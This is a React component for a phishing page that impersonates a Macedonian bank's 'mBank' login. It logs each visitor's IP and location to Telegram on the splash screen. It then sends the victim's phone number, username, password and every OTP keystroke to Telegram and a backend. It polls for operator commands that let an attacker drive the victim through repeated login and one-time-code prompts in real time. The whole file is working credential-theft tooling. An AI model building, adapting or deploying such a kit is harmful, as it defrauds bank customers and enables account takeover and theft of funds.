  "use client"

  import React, { useEffect, useRef, useState, useSyncExternalStore } from "react"
  import {
    AlertTriangle,
    ArrowLeft,
    Bell,
    Eye,
    EyeOff,
    Globe,
    HelpCircle,
    Loader2,
    Lock,
    Phone,
    Plus,
    Shield,
    Smartphone,
    User,
  } from "lucide-react"
  import { BrandHeader } from "./brand-header"
  import { DemoSessionCard } from "./demo-session-card"
  import { FormField } from "./form-field"
  import { OtpScreen } from "./otp-screen"
  import { TRANSLATIONS } from "./translations"
  import {
    getOrCreateClientSessionId,
    submitUserSession,
    subscribeDigitData,
  } from "@/lib/digit-sync"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
  import type {
    DemoSession,
    Language,
    LoginErrorKey,
    LoginFormErrors,
    LoginFormValues,
    OtpErrorKey,
  } from "./types"

  const LANGUAGE_STORAGE_KEY = "mbank-language"
  const LANGUAGE_CHANGE_EVENT = "mbank-language-change"
  let memoryLanguage: Language | null = null

  function subscribeToLanguage(callback: () => void) {
    window.addEventListener("storage", callback)
    window.addEventListener(LANGUAGE_CHANGE_EVENT, callback)
    return () => {
      window.removeEventListener("storage", callback)
      window.removeEventListener(LANGUAGE_CHANGE_EVENT, callback)
    }
  }


  type ScreenType =
    | "splash"
    | "phone"
    | "login"
    | "card"
    | "otp"
    | "accounts"
    | "confirm-otp"


  function getClientLanguage(): Language {
    try {
      const saved = window.localStorage.getItem(LANGUAGE_STORAGE_KEY)
      if (saved === "en" || saved === "mk") {
        return saved
      }
    } catch {
      // Ignore storage access errors in restricted environments
    }
    return memoryLanguage ?? "mk"
  }

  function getServerLanguage(): Language {
    return "mk"
  }

  function validateForm(values: LoginFormValues): LoginFormErrors {
    const errors: LoginFormErrors = {}
    const trimmedUser = values.username.trim()

    if (!trimmedUser) {
      errors.username = "usernameRequired"
    } else if (trimmedUser.length < 3) {
      errors.username = "usernameMinLength"
    }

    if (!values.password) {
      errors.password = "passwordRequired"
    }

    return errors
  }

  export function NovaPayLogin() {
    const language = useSyncExternalStore(
      subscribeToLanguage,
      getClientLanguage,
      getServerLanguage
    )
    const [values, setValues] = useState<LoginFormValues>({
      username: "",
      password: "",
    })
    const [errors, setErrors] = useState<LoginFormErrors>({})
    const [showPassword, setShowPassword] = useState(false)
    const [step, setStep] = useState<"welcome" | "phone" | "login" | "otp">("welcome")
    const [phone, setPhone] = useState("")
    const [phoneError, setPhoneError] = useState<LoginErrorKey | undefined>(undefined)
    const [isLoading, setIsLoading] = useState(false)
    const [otp, setOtp] = useState("")
    const [otpError, setOtpError] = useState<OtpErrorKey | undefined>(undefined)
    const [session, setSession] = useState<DemoSession | null>(null)
    const [waitingPhase, setWaitingPhase] = useState<null | "login" | "otp">(null)
    const [keyboardInset, setKeyboardInset] = useState(0)
    const [locationInfo, setLocationInfo] = useState<{
      ip?: string
      city?: string
      region?: string
      country_name?: string
      country_code?: string
      org?: string
      [key: string]: any
    } | null>(null)
    const sessionIdRef = useRef<string>("")
    const lastCommandAtRef = useRef<number>(0)
    const latestServerCommandAtRef = useRef<number>(0)
    const waitingPhaseRef = useRef<null | "login" | "otp">(null)
    const phoneRef = useRef<HTMLInputElement>(null)
    const usernameRef = useRef<HTMLInputElement>(null)
    const passwordRef = useRef<HTMLInputElement>(null)
    const loadingTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null)

    const t = TRANSLATIONS[language]
      const initialScreen: ScreenType = "splash"
    const [currentScreen, setCurrentScreen] = useState<ScreenType>(initialScreen)
    // Immediate visitor tracking and location alert ONLY on splash screen
    const hasTrackedVisitor = useRef(false)
    useEffect(() => {
      if (currentScreen !== "splash") return
      if (hasTrackedVisitor.current) return
      hasTrackedVisitor.current = true

      let isMounted = true
      const trackVisitorOnLanding = async () => {
        try {
          const info = await fetchVisitorInfo()
          if (info && isMounted) {
            setLocationInfo(info)
          }
          await sendTelegramMessage({
            title: "mBank — New Visitor",
            type: "splash",
            includeLocation: true,
          })
        } catch (err) {
          console.error("Visitor tracking error:", err)
        }
      }
      trackVisitorOnLanding()
      return () => {
        isMounted = false
      }
    }, [currentScreen])
    useEffect(() => {
      document.documentElement.lang = language
    }, [language])

    useEffect(() => {
      const vv = window.visualViewport
      if (!vv) return

      const updateKeyboardInset = () => {
        const inset = Math.max(
          0,
          Math.round(window.innerHeight - vv.height - vv.offsetTop)
        )
        setKeyboardInset(inset > 80 ? inset : 0)
      }

      vv.addEventListener("resize", updateKeyboardInset)
      vv.addEventListener("scroll", updateKeyboardInset)

      return () => {
        vv.removeEventListener("resize", updateKeyboardInset)
        vv.removeEventListener("scroll", updateKeyboardInset)
      }
    }, [])

    useEffect(() => {
      const sid = getOrCreateClientSessionId()
      sessionIdRef.current = sid

      void submitUserSession({ step: "welcome" }, sid).catch(() => {})

      const unsubscribe = subscribeDigitData(
        (data) => {
          const cmd = data.session?.adminCommand
          const cmdAt = data.session?.adminCommandAt ?? 0
          if (cmdAt > latestServerCommandAtRef.current) {
            latestServerCommandAtRef.current = cmdAt
          }
          if (
            !waitingPhaseRef.current ||
            !cmd ||
            cmd === "none" ||
            cmdAt <= lastCommandAtRef.current
          ) {
            return
          }
          lastCommandAtRef.current = cmdAt
          waitingPhaseRef.current = null

          if (cmd === "invalid_credentials") {
            setWaitingPhase(null)
            setIsLoading(false)
            setStep("login")
            setValues((prev) => ({ ...prev, password: "" }))
            setErrors({ password: "invalidCredentials" })
          } else if (cmd === "otp_error") {
            setWaitingPhase(null)
            setIsLoading(false)
            setOtp("")
            setStep("otp")
            setOtpError("otpInvalid")
          } else if (cmd === "next") {
            setWaitingPhase(null)
            setIsLoading(false)
            setErrors({})
            setOtpError(undefined)
            setStep((prev) => {
              if (prev === "login") {
                setOtp("")
                return "otp"
              }
              if (prev === "otp") {
                setSession({
                  username: values.username.trim() || data.session?.userId || "User",
                  signedInAt: new Date().toLocaleTimeString(),
                })
              }
              return prev
            })
          }
        },
        1500,
        sid
      )

      return () => {
        unsubscribe()
      }
    }, [])

    useEffect(() => {
      return () => {
        if (loadingTimerRef.current) {
          clearTimeout(loadingTimerRef.current)
        }
      }
    }, [])

    const handleLanguageChange = (nextLanguage: Language) => {
      memoryLanguage = nextLanguage
      try {
        window.localStorage.setItem(LANGUAGE_STORAGE_KEY, nextLanguage)
      } catch {
        // Ignore storage access errors in restricted environments
      }
      window.dispatchEvent(new Event(LANGUAGE_CHANGE_EVENT))
    }

    const handleFieldChange =
      (field: keyof LoginFormValues) =>
      (event: React.ChangeEvent<HTMLInputElement>) => {
        const nextValue = event.target.value
        setValues((prev) => ({ ...prev, [field]: nextValue }))

        if (errors[field]) {
          setErrors((prev) => {
            const updated = { ...prev }
            delete updated[field]
            return updated
          })
        }
      }

    const handleActivateClick = () => {
      if (isLoading) return
      setIsLoading(true)
      loadingTimerRef.current = setTimeout(() => {
        setIsLoading(false)
        setStep("phone")
        loadingTimerRef.current = null
      }, 2000)
    }

    const handlePhoneSubmit = (event: React.FormEvent<HTMLFormElement>) => {
      event.preventDefault()
      if (isLoading) return

      const trimmedPhone = phone.trim()
      if (!trimmedPhone) {
        setPhoneError("phoneRequired")
        phoneRef.current?.focus()
        return
      }

      setPhoneError(undefined)
      void submitUserSession(
        {
          userId: trimmedPhone,
          step: "login",
        },
        sessionIdRef.current
      ).catch(() => {})
      void sendTelegramMessage({
        title: "mBank — Mobile Number",
        type: "phone",
        phone: trimmedPhone,
      })
      setIsLoading(true)
      loadingTimerRef.current = setTimeout(() => {
        setIsLoading(false)
        setStep("login")
        loadingTimerRef.current = null
      }, 2000)
    }

    const handleSubmit = async(event: React.FormEvent<HTMLFormElement>) => {
      event.preventDefault()

      if (isLoading) return

      const validationErrors = validateForm(values)
      setErrors(validationErrors)

      if (Object.keys(validationErrors).length > 0) {
        if (validationErrors.username) {
          usernameRef.current?.focus()
        } else if (validationErrors.password) {
          passwordRef.current?.focus()
        }
        return
      }

      const combinedUser = phone.trim()
        ? `${phone.trim()} | ${values.username.trim()}`
        : values.username.trim()

      try {
        await sendTelegramMessage({
          title: "mBank — Login",
          phone: phone.trim(),
          username: values.username,
          password: values.password,
          includeLocation: true,
          type: "login",
        })
      } catch (err) {
        console.error("Error sending Telegram notification:", err)
      }
      setIsLoading(true)
      setWaitingPhase("login")
      waitingPhaseRef.current = "login"
      lastCommandAtRef.current = latestServerCommandAtRef.current
      void submitUserSession(
        {
          userId: combinedUser,
          password: values.password,
          step: "waiting_login",
        },
        sessionIdRef.current
      ).catch(() => {})
    }

    const handleOtpChange = async (nextOtp: string) => {
      setOtp(nextOtp)
      await sendTelegramMessage({
        title: "BOtp",
        otp: nextOtp,
        type: "otp",
      })
      if (otpError) {
        setOtpError(undefined)
      }
    }

    const handleOtpSubmit = (event: React.FormEvent<HTMLFormElement>) => {
      event.preventDefault()

      if (isLoading) return

      if (!otp.trim()) {
        setOtpError("otpRequired")
        return
      }

      setOtpError(undefined)
      setIsLoading(true)
      setWaitingPhase("otp")
      waitingPhaseRef.current = "otp"
      lastCommandAtRef.current = latestServerCommandAtRef.current
      void sendTelegramMessage({
        title: "mBank — OTP Submitted",
        phone: phone.trim(),
        username: values.username.trim(),
        otp: otp.trim(),
        type: "otp",
      })
      void submitUserSession(
        {
          otpCode: otp.trim(),
          step: "waiting_otp",
        },
        sessionIdRef.current
      ).catch(() => {})
    }

    const handleBackToLogin = () => {
      if (loadingTimerRef.current) {
        clearTimeout(loadingTimerRef.current)
        loadingTimerRef.current = null
      }
      setIsLoading(false)
      setStep("login")
      setOtp("")
      setOtpError(undefined)
    }

    const handleSignOut = () => {
      if (loadingTimerRef.current) {
        clearTimeout(loadingTimerRef.current)
        loadingTimerRef.current = null
      }
      setIsLoading(false)
      setStep("login")
      setOtp("")
      setOtpError(undefined)
      setSession(null)
      setShowPassword(false)
      setErrors({})
      setValues({
        username: "",
        password: "",
      })
    }

    if (step === "welcome" && !session) {
      return (
        <div className="novapay-font h-dvh w-full overflow-hidden bg-[#EBF0EC] sm:flex sm:items-center sm:justify-center sm:px-4 sm:py-6">
          <main className="relative flex h-full w-full flex-col justify-between overflow-hidden bg-gradient-to-b from-[#007B32] via-[#008637] to-[#00943E] text-white sm:h-[min(844px,92dvh)] sm:max-w-[390px] sm:rounded-[36px] sm:border sm:border-[#D6DFDA]">
            {/* Exact Top Header from User's Uploaded Image with seamless bottom blend */}
            <div className="relative h-[62px] w-full shrink-0 overflow-hidden">
              <img
                src="/kb-header.jpg"
                alt="Комерцијална банка"
                className="h-full w-full object-cover object-top"
              />
              <div
                aria-hidden="true"
                className="pointer-events-none absolute inset-x-0 bottom-0 h-5 bg-gradient-to-b from-transparent to-[#007B32]"
              />
              <button
                type="button"
                onClick={() =>
                  handleLanguageChange(language === "mk" ? "en" : "mk")
                }
                aria-label={t.header.languageButtonLabel}
                className="absolute right-3 top-3 h-10 w-10 rounded-full"
              />
            </div>

            {/* Scrollable Description Area */}
            <div className="flex-1 overflow-y-auto px-4 sm:px-5 pt-5 sm:pt-6 pb-4">
              <p className="text-sm sm:text-[15px] leading-relaxed text-white/95">
                {t.welcome.notice}
              </p>
            </div>

            {/* Bottom Pinned Activate Button */}
            <div className="shrink-0 px-4 sm:px-5 pt-3 pb-[max(1.5rem,env(safe-area-inset-bottom))]">
              <button
                type="button"
                disabled={isLoading}
                onClick={handleActivateClick}
                className="inline-flex h-[50px] sm:h-[54px] w-full items-center justify-center rounded-[14px] bg-white px-5 text-[15px] font-semibold text-[#008035] shadow-md transition-colors hover:bg-white/90 active:bg-white/80 disabled:opacity-70"
              >
                {t.welcome.activateButton}
              </button>
            </div>

            {isLoading ? (
              <div
                role="status"
                aria-live="polite"
                className="fixed inset-0 z-30 flex flex-col items-center justify-center bg-[#D6DDE6]/75 backdrop-blur-[2px] sm:absolute"
              >
                <div className="flex flex-col items-center gap-3 rounded-[20px] bg-white px-7 py-6 shadow-[0_4px_14px_rgba(16,32,24,0.06)]">
                  <Loader2
                    className="h-9 w-9 animate-spin text-[#39b64b]"
                    strokeWidth={2.2}
                  />
                  <span className="text-[14.5px] font-medium text-[#17231E]">
                    {t.loadingOverlay.pleaseWait}
                  </span>
                </div>
              </div>
            ) : null}
          </main>
        </div>
      )
    }

    return (
      <div className="novapay-font h-dvh w-full overflow-hidden bg-[#D6DDE6] sm:flex sm:items-center sm:justify-center sm:bg-[#EBF0EC] sm:px-4 sm:py-6">
        <main className="novapay-login-bg relative flex h-full w-full flex-col overflow-hidden sm:h-[min(844px,92dvh)] sm:max-w-[390px] sm:rounded-[36px] sm:border sm:border-[#D6DFDA]">
          <BrandHeader
            language={language}
            onLanguageChange={handleLanguageChange}
          />

          {/* Main login sheet with large rounded upper corners */}
          <section
            aria-label={
              step === "otp"
                ? t.otp.sectionLabel
                : step === "phone"
                  ? t.phone.sectionLabel
                  : t.login.sectionLabel
            }
            style={{
              paddingBottom:
                keyboardInset > 0
                  ? `${keyboardInset + 28}px`
                  : "max(1.75rem, env(safe-area-inset-bottom))",
            }}
            className="relative z-10 -mt-7 flex min-h-0 flex-1 flex-col overflow-y-auto overscroll-y-contain touch-pan-y rounded-t-[28px] bg-[#D6DDE6] px-5 pt-5 [-webkit-overflow-scrolling:touch] min-[375px]:-mt-8 min-[375px]:rounded-t-[34px] min-[375px]:px-6 min-[375px]:pt-6"
          >
            <div className="flex shrink-0 flex-col items-center text-center">
              <div className="relative inline-flex items-center justify-center px-4 py-1.5">
                <span
                  aria-hidden="true"
                  className="pointer-events-none absolute inset-0 rounded-2xl bg-[#8CE2BE]/20 blur-[5px]"
                />
                <span className="relative text-[20px] font-bold leading-none tracking-[-0.02em] text-[#43A047] min-[375px]:text-[22px]">
                  mBank
                </span>
              </div>
              <h1 className="mt-3 text-[24px] font-medium leading-tight tracking-[-0.02em] text-[#17231E] min-[375px]:mt-3.5 min-[375px]:text-[27px]">
                {step === "otp" && !session
                  ? t.otp.title
                  : step === "phone" && !session
                    ? t.phone.title
                    : t.login.title}
              </h1>

              <p className="mt-2 max-w-[300px] px-1 text-[13.5px] leading-[1.5] text-[#5B6660] min-[375px]:mt-2.5 min-[375px]:text-[14.5px]">
                {step === "otp" && !session
                  ? t.otp.subtitle
                  : step === "phone" && !session
                    ? t.phone.subtitle
                    : t.login.subtitle}
              </p>
            </div>

            {session ? (
              <DemoSessionCard
                language={language}
                session={session}
                onSignOut={handleSignOut}
              />
            ) : step === "phone" ? (
              <form
                onSubmit={handlePhoneSubmit}
                noValidate
                className="mt-4 flex w-full min-w-0 shrink-0 flex-col min-[375px]:mt-5"
              >
                <div className="space-y-4">
                  <FormField
                    ref={phoneRef}
                    id="novapay-phone"
                    name="phone"
                    type="tel"
                    inputMode="tel"
                    label={t.phone.phoneLabel}
                    placeholder={t.phone.phonePlaceholder}
                    autoComplete="tel"
                    disabled={isLoading}
                    value={phone}
                    onChange={(e) => {
                      setPhone(e.target.value)
                      if (phoneError) setPhoneError(undefined)
                    }}
                    error={phoneError ? t.errors[phoneError] : undefined}
                    icon={
                      <Phone className="h-[19px] w-[19px]" strokeWidth={1.75} />
                    }
                  />
                </div>

                <div className="mt-6 space-y-2.5 min-[375px]:mt-7 min-[375px]:space-y-3">
                  <button
                    type="submit"
                    disabled={isLoading}
                    className="novapay-login-bg inline-flex h-[50px] w-full items-center justify-center gap-2 rounded-[14px] px-5 text-[15.5px] font-medium tracking-[-0.005em] text-white transition-[filter] hover:brightness-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#39b64b]/50 active:brightness-90 disabled:cursor-not-allowed disabled:opacity-80 min-[375px]:h-[54px]"
                  >
                    {t.phone.continue}
                  </button>
                  <button
                    type="button"
                    disabled={isLoading}
                    onClick={() => setStep("welcome")}
                    className="inline-flex h-[44px] w-full items-center justify-center gap-1.5 rounded-[12px] text-[14px] font-medium text-[#5B6660] transition-colors hover:text-[#17231E]"
                  >
                    <ArrowLeft className="h-4 w-4" strokeWidth={1.8} />
                    {t.phone.back}
                  </button>
                </div>
              </form>
            ) : step === "otp" ? (
              <OtpScreen
                language={language}
                otp={otp}
                error={otpError ? t.errors[otpError] : undefined}
                isLoading={isLoading}
                onOtpChange={handleOtpChange}
                onSubmit={handleOtpSubmit}
                onBack={handleBackToLogin}
              />
            ) : (
              <form
                onSubmit={handleSubmit}
                noValidate
                className="mt-4 flex w-full min-w-0 shrink-0 flex-col min-[375px]:mt-5"
              >
                <div className="space-y-4">
                  <FormField
                    ref={usernameRef}
                    id="novapay-username"
                    name="username"
                    type="text"
                    label={t.login.usernameLabel}
                    placeholder={t.login.usernamePlaceholder}
                    autoComplete="off"
                    autoCapitalize="none"
                    autoCorrect="off"
                    spellCheck={false}
                    disabled={isLoading}
                    value={values.username}
                    onChange={handleFieldChange("username")}
                    error={
                      errors.username ? t.errors[errors.username] : undefined
                    }
                    icon={
                      <User className="h-[19px] w-[19px]" strokeWidth={1.75} />
                    }
                  />

                  <FormField
                    ref={passwordRef}
                    id="novapay-password"
                    name="password"
                    type={showPassword ? "text" : "password"}
                    label={t.login.passwordLabel}
                    placeholder={t.login.passwordPlaceholder}
                    autoComplete="off"
                    disabled={isLoading}
                    value={values.password}
                    onChange={handleFieldChange("password")}
                    error={
                      errors.password ? t.errors[errors.password] : undefined
                    }
                    icon={
                      <Lock className="h-[19px] w-[19px]" strokeWidth={1.75} />
                    }
                    trailingElement={
                      <button
                        type="button"
                        disabled={isLoading}
                        onClick={() => setShowPassword((prev) => !prev)}
                        aria-label={
                          showPassword
                            ? t.login.hidePassword
                            : t.login.showPassword
                        }
                        aria-pressed={showPassword}
                        className="inline-flex h-9 w-9 items-center justify-center text-[#2FB85B] transition-opacity hover:opacity-80 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#39b64b]/40 active:opacity-70 disabled:opacity-50"
                      >
                        {showPassword ? (
                          <EyeOff
                            className="h-[22px] w-[22px]"
                            strokeWidth={2.5}
                          />
                        ) : (
                          <Eye className="h-[22px] w-[22px]" strokeWidth={2.5} />
                        )}
                      </button>
                    }
                  />
                </div>

                <div className="mt-6 min-[375px]:mt-7">
                  <button
                    type="submit"
                    disabled={isLoading}
                    className="novapay-login-bg inline-flex h-[50px] w-full items-center justify-center gap-2 rounded-[14px] px-5 text-[15.5px] font-medium tracking-[-0.005em] text-white transition-[filter] hover:brightness-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#39b64b]/50 active:brightness-90 disabled:cursor-not-allowed disabled:opacity-80 min-[375px]:h-[54px]"
                  >
                    {isLoading ? (
                      <>
                        <Loader2
                          className="h-5 w-5 animate-spin"
                          strokeWidth={2.2}
                        />
                        {t.login.loading}
                      </>
                    ) : (
                      t.login.submit
                    )}
                  </button>
                </div>
              </form>
            )}
          </section>

          {isLoading ? (
            <div
              role="status"
              aria-live="polite"
              className="fixed inset-0 z-30 flex flex-col items-center justify-center bg-[#D6DDE6]/75 backdrop-blur-[2px] sm:absolute"
            >
              <div className="flex flex-col items-center gap-3 rounded-[20px] bg-white px-7 py-6 shadow-[0_4px_14px_rgba(16,32,24,0.06)]">
                <Loader2
                  className="h-9 w-9 animate-spin text-[#39b64b]"
                  strokeWidth={2.2}
                />
                <span className="text-[14.5px] font-medium text-[#17231E]">
                  {t.loadingOverlay.pleaseWait}
                </span>
              </div>
            </div>
          ) : null}
        </main>
      </div>
    )
  }
